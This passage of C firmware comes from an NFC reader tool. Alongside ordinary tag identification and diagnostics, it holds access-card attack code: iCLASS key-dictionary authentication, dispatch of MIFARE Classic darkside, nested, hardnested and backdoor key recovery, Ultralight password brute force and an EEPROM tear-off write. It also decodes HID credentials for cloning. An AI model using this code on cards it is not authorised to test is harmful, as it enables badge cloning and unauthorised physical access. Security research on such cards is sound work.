                iclass_calc_div_key(csn, ICLASS_KEYS[k].key, div_key, ICLASS_KEYS[k].elite);
                iclass_reader_mac(ccnr, div_key, mac);
                if (iclass_check_mac(mac)) {
                    in->iclass_authed  = true;
                    in->iclass_key_idx = (int8_t)k;
                    in->iclass_elite   = ICLASS_KEYS[k].elite;
                    break;
                }
                /* Failed CHECK — re-open the auth sequence (READCHECK) before the next key. */
                (void)iclass_readcheck_epurse(epurse);
                memcpy(ccnr, epurse, 8);
            }

            if (in->iclass_authed) {
                uint8_t blk6[8] = {0}, blk7[8] = {0}; bool got6 = false, got7 = false;
                for (uint8_t b = 6; b <= 9; b++) {
                    uint8_t d[8];
                    if (!iclass_read_block(b, d)) { break; }
                    iclass_stash_block(in, b, d);
                    in->iclass_app_read++;
                    if (b == 6) { memcpy(blk6, d, 8); got6 = true; }
                    if (b == 7) { memcpy(blk7, d, 8); got7 = true; }
                }
                if (got6 && got7) { iclass_decode_hid(blk6, blk7, in); }   /* PC2 */
                if (in->hid_present) {
                    snprintf(in->model, sizeof in->model, "HID iCLASS (%s)", in->hid_format);
                } else if (in->hid_secured) {
                    snprintf(in->model, sizeof in->model, "HID iCLASS \xC2\xB7 secured");
                }
            }
        }
    }

    s_reader->rfalFieldOff();

    /* ---- publish the snapshot (status tag + readout summary + a serial report) ---- */
    char spaced[3 * 8 + 1]; size_t sp = 0;
    for (int i = 0; i < 8; i++) { sp += snprintf(spaced + sp, sizeof spaced - sp, (i ? " %02X" : "%02X"), csn[i]); }
    char shorttag[16];
    snprintf(shorttag, sizeof shorttag, "%02X%02X%02X%02X..", csn[0], csn[1], csn[2], csn[3]);
    publish_status(shorttag);

    static const char *PM[4] = { "RA-only", "non-secured", "secured (locked)", "secured (open)" };
    char sum[192]; int n = 0;
    n += snprintf(sum + n, sizeof sum - n, "%s\n%s\nCSN %s", in->model, in->iclass_type, spaced);
    if (have_cfg) { n += snprintf(sum + n, sizeof sum - n, "\nkey-state: %s", PM[in->iclass_pagemap & 3]); }
    if (in->iclass_se) {
        n += snprintf(sum + n, sizeof sum - n, "\nSE/SEOS \xC2\xB7 needs external SAM");
    } else if (in->iclass_authed) {
        n += snprintf(sum + n, sizeof sum - n, "\nkey: %s \xC2\xB7 %u blocks",
                      ICLASS_KEYS[in->iclass_key_idx].name, in->iclass_app_read);
        if (in->hid_present) {
            if (in->hid_bits == 26 || in->hid_bits == 35 || in->hid_bits == 37) {
                n += snprintf(sum + n, sizeof sum - n, "\n%s \xC2\xB7 FC %lu \xC2\xB7 CN %lu",
                              in->hid_format, (unsigned long)in->hid_fc, (unsigned long)in->hid_cn);
            } else {
                n += snprintf(sum + n, sizeof sum - n, "\nWiegand %u-bit (raw)", in->hid_bits);
            }
        } else if (in->hid_secured) {
            n += snprintf(sum + n, sizeof sum - n, "\ncredential secured (transport key)");
        }
    } else {
        n += snprintf(sum + n, sizeof sum - n, "\nno dictionary key \xE2\x80\x94 app area locked");
    }
    publish_readout(sum);

    info_commit();

    ESP_LOGW(TAG, "==== iCLASS READ: %s (%s) ====", in->model, in->iclass_type);
    ESP_LOGW(TAG, "  CSN: %s  key-state=%u legacy=%d se=%d", spaced, in->iclass_pagemap, (int)legacy, (int)in->iclass_se);
    if (in->iclass_authed) {
        ESP_LOGW(TAG, "  AUTH OK key='%s' elite=%d app_blocks=%u",
                 ICLASS_KEYS[in->iclass_key_idx].name, (int)in->iclass_elite, in->iclass_app_read);
    }
    if (in->hid_present) {
        ESP_LOGW(TAG, "  HID Wiegand %s: FC=%lu CN=%lu (%u bits)",
                 in->hid_format, (unsigned long)in->hid_fc, (unsigned long)in->hid_cn, in->hid_bits);
    } else if (in->hid_secured) {
        ESP_LOGW(TAG, "  HID credential present but DES/3DES wrapped (no transport key) — labelled secured");
    }
    for (size_t off = 0; off < s_dump_len && off < 80; off += 8) {
        ESP_LOGW(TAG, "  blk %u: %02X %02X %02X %02X %02X %02X %02X %02X", (unsigned)(off / 8),
                 s_dump[off+0], s_dump[off+1], s_dump[off+2], s_dump[off+3],
                 s_dump[off+4], s_dump[off+5], s_dump[off+6], s_dump[off+7]);
    }
    ESP_LOGW(TAG, "=====================================================");
    return true;
}

/* Gather everything about the activated device into the back result slot + dump buffer,
 * publish the snapshot, and log a clone-grade report over serial. */
/* RD23 — cheap, non-destructive gen1a backdoor check, run at the end of a MIFARE Classic read (the
 * card is already in NFC-A poll mode + the field freshly cycled from classic_dump). A normal Classic
 * ignores the 7-bit 0x40 wake, so this just times out on a non-magic tag. Defined with the magic
 * engine below; only sets in->magic_class. */
static void magic_autodetect_gen1a(nocsif_nfc_info_t *in);

/* ====================================================================================
 * UL — MIFARE Ultralight / NTAG21x parallel path (nfc_ul.c). A protocol family separate from MIFARE
 * Classic (no CRYPTO1). The attacks run on the worker like the Classic ones; here we adapt the
 * ST25R3916 / RFAL primitives to the hardware-agnostic nocsif_ul_ops_t vtable that nfc_ul.c drives,
 * and route the activated Type-2 tag to it from identify_and_read's Type-2 branch.
 * ==================================================================================== */

/* ops->xcvr — one ISO14443-3A reader transceive, standard framing (CRC + parity auto / stripped). */
static int ul_ops_xcvr(void *ctx, const uint8_t *tx, uint16_t txlen,
                       uint8_t *rx, uint16_t rxcap, uint16_t *rxout)
{
    (void)ctx;
    if (s_reader == NULL) { return -1; }
    uint16_t actLen = 0;
    ReturnCode e = s_reader->rfalTransceiveBlockingTxRx((uint8_t *)tx, txlen, rx, rxcap, &actLen,
                                                        (uint32_t)RFAL_TXRX_FLAGS_DEFAULT,
                                                        rfalConvMsTo1fc(20));
    if (rxout != NULL) { *rxout = actLen; }
    return (e == ERR_NONE) ? 0 : -1;
}

/* ops->reselect — power-cycle the field + WUPA + SELECT the activated UID (back to fresh ACTIVE). */
static int ul_ops_reselect(void *ctx)
{
    const rfalNfcDevice *dev = (const rfalNfcDevice *)ctx;
    return (dev != NULL && nfca_fresh_select(dev)) ? 0 : -1;
}

/* ops->tear_write — transmit a T2T WRITE (0xA2) then cut the RF field `tear_us` after the command is
 * fully on the air, interrupting the card's EEPROM program. Leaves the field OFF (caller reselects).
 * BlockingTx returns the instant the command is sent and the chip is armed to receive — the precise
 * moment to start the tear clock; we busy-wait the delay and drop the carrier. */
static int ul_ops_tear_write(void *ctx, uint8_t page, const uint8_t data[4], uint32_t tear_us, int *acked)
{
    (void)ctx;
    if (s_reader == NULL) { if (acked != NULL) { *acked = -1; } return -1; }
    uint8_t  tx[6] = { 0xA2u, page, data[0], data[1], data[2], data[3] };
    uint8_t  rx[8];
    uint16_t rl = 0;
    ReturnCode tr = s_reader->rfalTransceiveBlockingTx(tx, (uint16_t)sizeof tx, rx, (uint16_t)sizeof rx,
                                                       &rl, (uint32_t)RFAL_TXRX_FLAGS_DEFAULT,
                                                       rfalConvMsTo1fc(10));
    if (tr != ERR_NONE) {
        s_reader->rfalFieldOff();
        if (acked != NULL) { *acked = -1; }
        return -1;
    }
    if (tear_us > 0u) { esp_rom_delay_us(tear_us); }
    s_reader->rfalFieldOff();
    (void)s_reader->rfalTransceiveBlockingRx();   /* drain the dangling RX so RFAL returns to idle */
    if (acked != NULL) { *acked = 0; }            /* we deliberately cut before confirming the ACK */
    return 0;
}

static void ul_ops_logf(void *ctx, const char *line) { (void)ctx; ESP_LOGW(TAG, "UL: %s", line); }

static nocsif_ul_ops_t ul_make_ops(const rfalNfcDevice *dev)
{
    nocsif_ul_ops_t ops;
    ops.ctx        = (void *)dev;
    ops.xcvr       = ul_ops_xcvr;
    ops.reselect   = ul_ops_reselect;
    ops.tear_write = ul_ops_tear_write;
    ops.logf       = ul_ops_logf;
    return ops;
}

/* Cancel predicate for the bounded brute / multi-cycle tear: the operator's cancel flag, or the run's
 * wall-clock budget (so a bounded sweep can't hold the shared-SPI lock past a few seconds). */
static int ul_cancel_cb(void *ctx)
{
    (void)ctx;
    if (s_ul_cancel) { return 1; }
    if (s_ul_deadline_us != 0 && esp_timer_get_time() > s_ul_deadline_us) { return 1; }
    return 0;
}

/* Attack (a) — route a freshly-activated Type-2 tag to the PWD_AUTH recovery. Re-identifies + reads it
 * through nfc_ul (the module read path) then walks the password candidates. */
static void ul_pwd_run(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    s_ul_pwd_req   = false;   /* one-shot */
    s_ul_pwd_state = (int)NOCSIF_NFC_UL_RUNNING;
    memset(&s_ul_pwd, 0, sizeof s_ul_pwd);

    nocsif_ul_ops_t ops = ul_make_ops(dev);
    /* Re-activate into a clean low-level ACTIVE state before the module path runs (the normal read
     * above left the high-level poller mid-flow; everything here uses the low-level transceive that
     * pairs with nfca_fresh_select). */
    if (ops.reselect(ops.ctx) != 0) {
        s_ul_pwd_state = (int)NOCSIF_NFC_UL_NOCARD;
        snprintf(s_ul_pwd.msg, sizeof s_ul_pwd.msg, "Tag left the field before the run.");
        publish_status("none"); publish_readout(s_ul_pwd.msg);
        return;
    }
    nocsif_ul_ident_t id;
    nocsif_ul_identify(&ops, &id);
    snprintf(in->model, sizeof in->model, "%s", id.model);

    /* Exercise the module read path (full page dump into the shared read image). */
    if (ops.reselect(ops.ctx) == 0) {
        uint16_t pr = 0;
        s_dump_len = nocsif_ul_dump(&ops, &id, s_dump, s_dump_cap, &pr);
        in->read_blocks = pr;
    }

    if (!id.supports_pwd) {
        s_ul_pwd_state = (int)NOCSIF_NFC_UL_UNSUPPORTED;
        snprintf(s_ul_pwd.msg, sizeof s_ul_pwd.msg, "%s has no 32-bit password (PWD_AUTH).", id.model);
        publish_status("n/a");
        publish_readout(s_ul_pwd.msg);
        ESP_LOGW(TAG, "UL PWD: %s", s_ul_pwd.msg);
        return;
    }

    /* Best-effort: note whether protection is actually armed (AUTH0 in CFG0 byte 3 < last page). */
    if (id.cfg_page != 0) {
        uint8_t c[2] = { 0x30u, id.cfg_page }, rx[16]; uint16_t rl = 0;
        if (ops.reselect(ops.ctx) == 0 &&
            ops.xcvr(ops.ctx, c, 2, rx, sizeof rx, &rl) == 0 && rl >= 4) {
            s_ul_pwd.protection_off = (rx[3] >= (uint8_t)id.total_pages);
        }
    }

    nocsif_ul_pwd_mode_t mode = s_ul_pwd_brute ? NOCSIF_UL_PWD_BRUTE : NOCSIF_UL_PWD_DICT;
    s_ul_cancel      = false;
    s_ul_deadline_us = esp_timer_get_time() + (int64_t)(s_ul_pwd_brute ? 8000000 : 4000000); /* 8s brute / 4s dict */
    nocsif_ul_pwd_attack(&ops, mode, s_ul_brute_start, s_ul_brute_count, ul_cancel_cb, NULL, &s_ul_pwd);
    s_ul_deadline_us = 0;

    s_ul_pwd_state = (int)NOCSIF_NFC_UL_DONE;
    publish_status(s_ul_pwd.found ? "pwd" : "no");
    publish_readout(s_ul_pwd.msg);
    ESP_LOGW(TAG, "UL PWD (%s): tried=%u/%u found=%d%s — %s",
             s_ul_pwd_brute ? "brute" : "dict", (unsigned)s_ul_pwd.tried, (unsigned)s_ul_pwd.budget,
             (int)s_ul_pwd.found, s_ul_pwd.protection_off ? " [AUTH0 off]" : "", s_ul_pwd.msg);
}

/* Attack (b) — route a freshly-activated Type-2 tag to the EEPROM tear-off. */
static void ul_tear_run(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    s_ul_tear_req   = false;   /* one-shot */
    s_ul_tear_state = (int)NOCSIF_NFC_UL_RUNNING;
    memset(&s_ul_tear, 0, sizeof s_ul_tear);

    nocsif_ul_ops_t ops = ul_make_ops(dev);
    /* Clean low-level ACTIVE state before the module path (see ul_pwd_run). */
    if (ops.reselect(ops.ctx) != 0) {
        s_ul_tear_state = (int)NOCSIF_NFC_UL_NOCARD;
        snprintf(s_ul_tear.msg, sizeof s_ul_tear.msg, "Tag left the field before the run.");
        publish_status("none"); publish_readout(s_ul_tear.msg);
        return;
    }
    nocsif_ul_ident_t id;
    nocsif_ul_identify(&ops, &id);
    snprintf(in->model, sizeof in->model, "%s", id.model);

    s_ul_cancel      = false;
    s_ul_deadline_us = esp_timer_get_time() + (int64_t)10000000;   /* 10 s ceiling on the run */
    nocsif_ul_tearoff(&ops, s_ul_tear_page, s_ul_tear_data, s_ul_tear_us, s_ul_tear_cycles,
                      ul_cancel_cb, NULL, &s_ul_tear);
    s_ul_deadline_us = 0;

    s_ul_tear_state = (int)NOCSIF_NFC_UL_DONE;
    publish_status(s_ul_tear.changed ? "tear" : "done");
    publish_readout(s_ul_tear.msg);
    ESP_LOGW(TAG, "UL tear: page=%u us=%u cycles=%u changed=%d matched=%d — %s",
             s_ul_tear.page, (unsigned)s_ul_tear.tear_us, (unsigned)s_ul_tear.cycles,
             (int)s_ul_tear.changed, (int)s_ul_tear.matched_write, s_ul_tear.msg);
}

static void identify_and_read(const rfalNfcDevice *dev)
{
    nocsif_nfc_info_t *in = info_begin();
    in->present = true;
    uint8_t ul = dev->nfcidLen; if (ul > NOCSIF_NFC_UID_MAX) { ul = NOCSIF_NFC_UID_MAX; }
    if (dev->nfcid != NULL) { memcpy(in->uid, dev->nfcid, ul); }
    in->uid_len = ul;
    s_dump_len  = 0;

    /* RFAL tags the discovered/activated device with the RFAL_NFC_LISTEN_TYPE_* enumerators
     * (NFC-A=0, -B=1, -F=2, -V=3, ST25TB=4) — rfalNfcPollCollResolution sets devList[].type to
     * those and rfalNfcPollActivation switches on them; it never promotes .type to a POLL_TYPE_*.
     * (Matching POLL_TYPE_* here is the long-standing #305 bug: it never matched, so every tag fell
     * to default -> "Unknown HF tag", 0 bytes, even though the UID read fine.) */
    switch (dev->type) {
    case RFAL_NFC_LISTEN_TYPE_NFCA: {
        in->family = NOCSIF_NFC_FAM_A;
        snprintf(in->tech, sizeof in->tech, "NFC-A");
        in->has_atqa_sak = true;
        in->atqa[0] = dev->dev.nfca.sensRes.anticollisionInfo;
        in->atqa[1] = dev->dev.nfca.sensRes.platformInfo;
        in->sak     = dev->dev.nfca.selRes.sak;
        uint8_t sak = in->sak;
        if (sak & 0x20U) {                               /* ISO-DEP / Type 4 */
            snprintf(in->standard, sizeof in->standard, "ISO14443-4A (ISO-DEP / Type 4)");
            /* Try the EMV app-select first (SELECT PPSE ...). A payment card answers with its public
             * scheme/label (no PAN or other card data is read); anything else fails PPSE cleanly and
             * we fall back to the DESFire/4A probe. */
            if (emv_read(in)) {
                snprintf(in->model, sizeof in->model, "%s", in->emv_scheme[0] ? in->emv_scheme : "EMV card");
            } else {
                /* T8 / T9 — MIFARE DESFire application/file directory + MIFARE Plus security level,
                 * read over the wrapped native command set (GET_VERSION identifies, then the keyless
                 * directory walk). Falls through to a generic ISO-DEP label for any other Type-4. */
                if (!isodep_deep_probe(in)) {
                    snprintf(in->model, sizeof in->model, "ISO14443-4 card");
                }
                t4t_ndef_read(in);                       /* T18: pull the Type-4 NDEF message, if any */
            }
        } else if ((sak & 0x08U) == 0x00U) {             /* Type 2 (NTAG / Ultralight): SAK bit 3 clear */
            snprintf(in->standard, sizeof in->standard, "ISO14443-3A / Type 2 (T2T)");
            in->block_size  = 4;
            in->block_count = 16;                        /* plain-Ultralight default until GET_VERSION says more */
            snprintf(in->model, sizeof in->model, "MIFARE Ultralight / NTAG");

            /* Read the mandatory first pages BEFORE the optional GET_VERSION. A plain MIFARE Ultralight
             * (MF0ICU1) does not support GET_VERSION (0x60) and HALTS on the unexpected command, which
             * kills the READ that follows — that is exactly why the first working read returned 0 blocks.
             * 16 pages = 64 B covers a whole Ultralight and the UID/CC/first user pages of any NTAG. */
            t2t_dump_range(in, 0, 16);

            /* Best-effort GET_VERSION for the exact model + full geometry. Tags that support it
             * (NTAG21x / Ultralight-EV1) answer and are NOT halted, so it is safe to extend the dump to
             * their real size afterwards; on a plain Ultralight it just fails and we keep the 16 pages. */
            uint8_t cmd = 0x60; uint8_t v[16]; uint16_t vl = 0;
            if (nfc_xchg(&cmd, 1, v, sizeof v, &vl, RFAL_FWT_NONE) == ERR_NONE && vl >= 7) {
                memcpy(in->version, v, NOCSIF_NFC_VER_MAX);
                in->version_len = NOCSIF_NFC_VER_MAX;
                classify_t2t_version(v, in);             /* sets model + block_count/mem_bytes */
                if (in->block_count > 16) { t2t_dump_range(in, 16, in->block_count); }
                /* T6 — NXP NTAG21x / Ultralight-EV1 read counter + originality signature. */
                if (v[1] == 0x04) { ntag_counter_and_sig(in); }
            } else {
                /* T6 — no GET_VERSION: a plain Ultralight, or an Ultralight-C (which has none).
                 * Probe the UL-C 3DES AUTHENTICATE with the factory default, then the UL-C dictionary
                 * (health / clone / known-key hint — never reveals or changes the key). */
                in->ulc_auth = ulc_auth_probe(&in->ulc_key_idx);
                if (in->ulc_auth != 0) { snprintf(in->model, sizeof in->model, "MIFARE Ultralight C"); }
            }
            /* UL parallel path (nfc_ul): route a requested Ultralight / NTAG attack to the activated
             * Type-2 tag — password (PWD_AUTH) recovery, or the EEPROM tear-off. Branches on the
             * request flag exactly like the Classic family does above; the normal read stays untouched. */
            if (s_ul_pwd_req)       { ul_pwd_run(dev, in); }
            else if (s_ul_tear_req) { ul_tear_run(dev, in); }
        } else {                                         /* MIFARE Classic family */
            snprintf(in->standard, sizeof in->standard, "ISO14443-3A / MIFARE Classic");
            classify_classic_sak(sak, in);
            if (s_fm11_req)           { classic_fm11_run(dev, in); }        /* Fudan FM11RF08S / FM11RF08 backdoor dump + static-nested (NONE => falls back to dictionary dump inside) */
            else if (s_autopwn_req)        { classic_autopwn(dev, in); }        /* TL18 autopwn: dict -> nested  */
            else if (s_darkside_rf_req)    { classic_darkside_run(dev, in); }   /* TL16 darkside, straight at card */
            else if (s_hardnested_req){ classic_hardnested_collect(dev, in); } /* TL5 hardnested nonce collect */
            else if (s_nested_recover_req) { classic_nested_recover(dev, in); } /* TL3/TL4 nested key recovery  */
            else if (s_nested_req)    { classic_nested_probe(dev, in); }   /* TL1 nested feasibility probe */
            else {
                classic_dump(dev, in);                            /* T7: dictionary-attack + block dump */
                magic_autodetect_gen1a(in);                       /* RD23: gen1a backdoor badge (non-destructive) */
                saflok_try(dev, in);                              /* #4: Saflok/dormakaba 1K decode (UID->key sector 0) */
                /* AUTO-ESCALATE: a plain tap that opened >=1 sector but left locked sectors digs the big
                 * (~2475-key) dictionary on JUST the gaps (bounded ~60 s, recovered sectors skipped), so a
                 * card whose locked sectors use a common-but-non-default key opens on a tap instead of only
                 * under the explicit Recover keys. The dug key is folded into the dictionary by the post-read
                 * flush (do_read), so the next tap is instant. Needs an anchor (>=1 opened): a 0/N card is
                 * non-standard and is left to the explicit autopwn (dict -> darkside -> nested). */
                if (in->mf_sectors_found > 0 && in->mf_sectors_total > in->mf_sectors_found) {
                    publish_readout("Locked sectors \xE2\x80\x94 deeper key search\xE2\x80\xA6");
                    classic_dump(dev, in, true);                  /* big-dict gap-fill of the remaining sectors */
                }
            }
        }
        break;
    }
    case RFAL_NFC_LISTEN_TYPE_NFCB:
        in->family = NOCSIF_NFC_FAM_B;
        snprintf(in->tech, sizeof in->tech, "NFC-B");
        snprintf(in->standard, sizeof in->standard, "ISO14443-B");
        /* NFC-B payment cards are ISO-DEP too — try the EMV flow before the generic label. */
        if (emv_read(in)) { snprintf(in->model, sizeof in->model, "%s", in->emv_scheme[0] ? in->emv_scheme : "EMV card"); }
        else {
            snprintf(in->model, sizeof in->model, "ISO14443-B card");
            t4t_ndef_read(in);                           /* T18: NFC-B Type-4 NDEF, if any */
        }
        break;
    case RFAL_NFC_LISTEN_TYPE_NFCF:
        in->family = NOCSIF_NFC_FAM_F;
        snprintf(in->tech, sizeof in->tech, "NFC-F");
        snprintf(in->standard, sizeof in->standard, "FeliCa / ISO18092");
        snprintf(in->model, sizeof in->model, "FeliCa (IDm)");
        felica_dump(dev, in);        /* T5: system-code poll + enumeration + open-service block dump */
        break;
    case RFAL_NFC_LISTEN_TYPE_NFCV:
        in->family = NOCSIF_NFC_FAM_V;
        snprintf(in->tech, sizeof in->tech, "NFC-V");
        snprintf(in->standard, sizeof in->standard, "ISO15693 / Type 5");
        in->has_dsfid = true;
        in->dsfid     = dev->dev.nfcv.InvRes.DSFID;
        snprintf(in->model, sizeof in->model, "ISO15693 tag");
        nfcv_dump(dev, in);
        break;
    case RFAL_NFC_LISTEN_TYPE_ST25TB:
        in->family = NOCSIF_NFC_FAM_ST25TB;
        snprintf(in->tech, sizeof in->tech, "ST25TB");
        snprintf(in->standard, sizeof in->standard, "ISO14443-2B' / ST25TB");
        snprintf(in->model, sizeof in->model, "ST25TB / SRIxx");
        st25tb_dump(dev, in);        /* T15: Get_UID + data-block dump + system / OTP block */
        break;
    default:
        in->family = NOCSIF_NFC_FAM_NONE;
        snprintf(in->tech, sizeof in->tech, "HF");
        snprintf(in->standard, sizeof in->standard, "HF tag (type %d)", (int)dev->type);
        snprintf(in->model, sizeof in->model, "Unknown HF tag");
        break;
    }

    /* Short status tag + a multi-line readout summary + a clone-grade serial report. */
    char compact[2 * NOCSIF_NFC_UID_MAX + 1]; size_t cp = 0;
    char spaced [3 * NOCSIF_NFC_UID_MAX + 1]; size_t sp = 0;
    for (uint8_t i = 0; i < in->uid_len; i++) {
        cp += snprintf(compact + cp, sizeof compact - cp, "%02X", in->uid[i]);
        sp += snprintf(spaced  + sp, sizeof spaced  - sp, (i ? " %02X" : "%02X"), in->uid[i]);
    }
    char shorttag[16];
    snprintf(shorttag, sizeof shorttag, "%.8s%s", compact, (in->uid_len > 4) ? ".." : "");
    publish_status(shorttag);

    char sum[192]; int k = 0;
    k += snprintf(sum + k, sizeof sum - k, "%s\n%s\nUID %s", in->model, in->standard, spaced);
    if (in->mem_bytes)        { k += snprintf(sum + k, sizeof sum - k, "\n%u B", (unsigned)in->mem_bytes); }
    if (in->writable == 1)    { k += snprintf(sum + k, sizeof sum - k, " \xC2\xB7 writable"); }
    else if (in->writable == 0) { k += snprintf(sum + k, sizeof sum - k, " \xC2\xB7 locked"); }
    if (in->mf_sectors_total) { k += snprintf(sum + k, sizeof sum - k, "\n%u/%u sectors recovered",
                                              in->mf_sectors_found, in->mf_sectors_total); }   /* T7 */
    if (in->ndef_present)     { k += snprintf(sum + k, sizeof sum - k, in->ndef_len ? "\nNDEF %u B" : "\nNDEF empty",
                                              (unsigned)in->ndef_len); }                        /* T18 */
    if (in->family == NOCSIF_NFC_FAM_ST25TB && in->st25tb_sys_valid) {                          /* T15 */
        k += snprintf(sum + k, sizeof sum - k, "\nchip %02X \xC2\xB7 sys %02X%02X%02X%02X",
                      in->st25tb_chip_id, in->st25tb_system[0], in->st25tb_system[1],
                      in->st25tb_system[2], in->st25tb_system[3]);
    }
    if (in->family == NOCSIF_NFC_FAM_F && in->felica_syscode) {                                 /* T5 */
        k += snprintf(sum + k, sizeof sum - k, "\nsys %04X", in->felica_syscode);
        if (in->felica_service) { k += snprintf(sum + k, sizeof sum - k, " \xC2\xB7 svc %04X", in->felica_service); }
    }
    publish_readout(sum);

    info_commit();

    ESP_LOGW(TAG, "==== TAG READ: %s (%s) ====", in->model, in->tech);
    ESP_LOGW(TAG, "  UID: %s (%u bytes)  standard=%s", spaced, in->uid_len, in->standard);
    if (in->has_atqa_sak) { ESP_LOGW(TAG, "  ATQA: %02X %02X   SAK: %02X", in->atqa[0], in->atqa[1], in->sak); }
    if (in->version_len)  { ESP_LOGW(TAG, "  GET_VERSION: %02X %02X %02X %02X %02X %02X %02X %02X",
                                     in->version[0], in->version[1], in->version[2], in->version[3],
                                     in->version[4], in->version[5], in->version[6], in->version[7]); }
    if (in->has_dsfid)    { ESP_LOGW(TAG, "  DSFID: %02X", in->dsfid); }
    if (in->family == NOCSIF_NFC_FAM_ST25TB) {   /* T15 */
        ESP_LOGW(TAG, "  ST25TB chip_id=%02X sys_valid=%d sys=%02X%02X%02X%02X",
                 in->st25tb_chip_id, (int)in->st25tb_sys_valid,
                 in->st25tb_system[0], in->st25tb_system[1], in->st25tb_system[2], in->st25tb_system[3]);
    }
    if (in->family == NOCSIF_NFC_FAM_F) {        /* T5 */
        ESP_LOGW(TAG, "  FeliCa syscode=%04X service=%04X systems=%u PMm=%02X%02X%02X%02X%02X%02X%02X%02X",
                 in->felica_syscode, in->felica_service, in->felica_sys_count,
                 in->felica_pmm[0], in->felica_pmm[1], in->felica_pmm[2], in->felica_pmm[3],
                 in->felica_pmm[4], in->felica_pmm[5], in->felica_pmm[6], in->felica_pmm[7]);
    }
    ESP_LOGW(TAG, "  memory: %u bytes, %u x %u, read %u blocks (%u bytes), writable=%d",
             (unsigned)in->mem_bytes, in->block_count, in->block_size,
             in->read_blocks, (unsigned)((uint32_t)in->read_blocks * in->block_size), in->writable);
    for (size_t off = 0; off < s_dump_len && off < 256; off += 16) {
        char ln[64]; size_t lp = 0;
        for (size_t i = 0; i < 16 && (off + i) < s_dump_len; i++) {
            lp += snprintf(ln + lp, sizeof ln - lp, "%02X ", s_dump[off + i]);
        }
        ESP_LOGW(TAG, "  %04X: %s", (unsigned)off, ln);
    }
    ESP_LOGW(TAG, "=====================================================");
}

/* Hex a UID into a space-separated string (bounded). */
static void uid_to_str(const uint8_t *uid, uint8_t len, char *out, size_t outsz)
{
    out[0] = 0;
    for (uint8_t i = 0; i < len; i++) {
        char b[4]; snprintf(b, sizeof b, "%02X%s", uid[i], (i + 1 < len) ? " " : "");
        strncat(out, b, outsz - strlen(out) - 1);
    }
}

/* W4b — bounded failure-path presence probe + card-detected indicator (extends the Wave-4-A NFC-A
 * diagnostic to EVERY HF technology). The high-level rfalNfcDiscover state machine hides WHY a read
 * failed: on a drop it just rolls the loop over, so the owner can't tell "weak coupling / nothing
 * there" from "a card answered but I couldn't finish". When a read failed, drive each poller DIRECTLY
 * once to capture the ground truth:
 *   - NFC-A:  WUPA -> ATQA, anticollision -> UID/cascade/SAK (+random-UID, +ISO-DEP flags). Pins the
 *             drop to detection vs anticollision vs ISO-DEP RATS/PPS activation.
 *   - NFC-B:  ALLB_REQ (WUPB) -> SENSB_RES -> PUPI (task 1: "NFC-B card, UID …" beats silence).
 *   - NFC-V:  Inventory -> 8-byte UID.
 *   - NFC-F:  SENSF_REQ presence (FeliCa).
 * Sets s_card_present (task 2) and surfaces the result on the Read screen via publish_readout:
 * "Card detected (NFC-B) · UID … · couldn't complete the read" vs the normal "Place a tag …". Logs
 * IDENTIFIERS ONLY (ATQA/SAK/UID/tech) — never card data — and leaves the field off (bounded-logging
 * rule). Amplitude/phase loading was considered as a presence signal but this board's Measure
 * Amplitude is unreliable for absolute loading (see the self-test notes), so a tech reply — definitive
 * — is used instead. The caller throttles this to ~1/s so a card held in the field can't spam the bus. */
static void nfc_presence_diag(int maxState)
{
    if (s_nfc == NULL || s_reader == NULL) { return; }

    /* Own the field at the low level — drop whatever half-finished state the SM left behind. */
    s_nfc->rfalNfcDeactivate(false);
    for (int i = 0; i < 6; i++) { s_nfc->rfalNfcWorker(); vTaskDelay(pdMS_TO_TICKS(1)); }

    s_nfc->rfalNfcaPollerInitialize();
    s_reader->rfalFieldOff();
    vTaskDelay(pdMS_TO_TICKS(6));
    if (s_reader->rfalFieldOnAndStartGT() != ERR_NONE) {
        ESP_LOGW(TAG, "scan diag: field-on failed");
        return;
    }

    char rd[112];

    /* ---- NFC-A ---- */
    rfalNfcaSensRes sens;
    if (s_nfc->rfalNfcaPollerCheckPresence(RFAL_14443A_SHORTFRAME_CMD_WUPA, &sens) == ERR_NONE) {
        uint16_t atqa = (uint16_t)sens.anticollisionInfo | ((uint16_t)sens.platformInfo << 8);
        bool           collPending = false;
        rfalNfcaSelRes sel;  memset(&sel, 0, sizeof sel);
        uint8_t        uid[RFAL_NFCA_CASCADE_3_UID_LEN]; memset(uid, 0, sizeof uid);
        uint8_t        uidLen = 0;
        ReturnCode cr = s_nfc->rfalNfcaPollerSingleCollisionResolution(1, &collPending, &sel, uid, &uidLen);
        s_card_present = 1;
        if (cr != ERR_NONE) {
            ESP_LOGW(TAG, "scan diag: ATQA=%04X but ANTICOLLISION failed (err=%d) — SDD/cascade drop "
                          "(random-UID churn or a cascade-level the poller rejected)", atqa, (int)cr);
            snprintf(rd, sizeof rd, "Card detected (NFC-A, ATQA %04X) \xC2\xB7 anticollision failed \xC2\xB7 reposition", atqa);
            publish_readout(rd);
            s_reader->rfalFieldOff();
            return;
        }
        char uidstr[3 * RFAL_NFCA_CASCADE_3_UID_LEN + 1];
        uid_to_str(uid, (uidLen < RFAL_NFCA_CASCADE_3_UID_LEN) ? uidLen : RFAL_NFCA_CASCADE_3_UID_LEN, uidstr, sizeof uidstr);
        int  cascade = (uidLen == 4) ? 1 : (uidLen == 7) ? 2 : (uidLen == 10) ? 3 : 0;
        bool randUid = (uidLen == 4 && uid[0] == 0x08U);   /* ISO14443-3: single-size random UID marker */
        bool isodep  = (sel.sak & 0x20U) != 0U;
        ESP_LOGW(TAG, "scan diag: ATQA=%04X SAK=%02X UID[%u]=%s casc=%d%s%s coll=%d — anticollision+SELECT "
                      "OK, so %s", atqa, sel.sak, uidLen, uidstr, cascade,
                 randUid ? " RANDOM(08)" : "", isodep ? " ISO-DEP" : "", (int)collPending,
                 isodep ? "the drop is at ISO-DEP RATS/PPS activation, NOT detection/anticollision"
                        : "any drop is protocol-specific past SELECT");
        snprintf(rd, sizeof rd, "Card detected (NFC-A%s) \xC2\xB7 UID %s \xC2\xB7 %s",
                 isodep ? ", ISO-DEP" : "", uidstr,
                 isodep ? "activation (RATS/PPS) failed" : "couldn't complete the read");
        publish_readout(rd);
        s_reader->rfalFieldOff();
        return;
    }

    /* ---- NFC-B (ISO14443-B) ---- */
    if (s_nfc->rfalNfcbPollerInitialize() == ERR_NONE) {
        rfalNfcbSensbRes sensb;  memset(&sensb, 0, sizeof sensb);
        uint8_t sensbLen = 0;
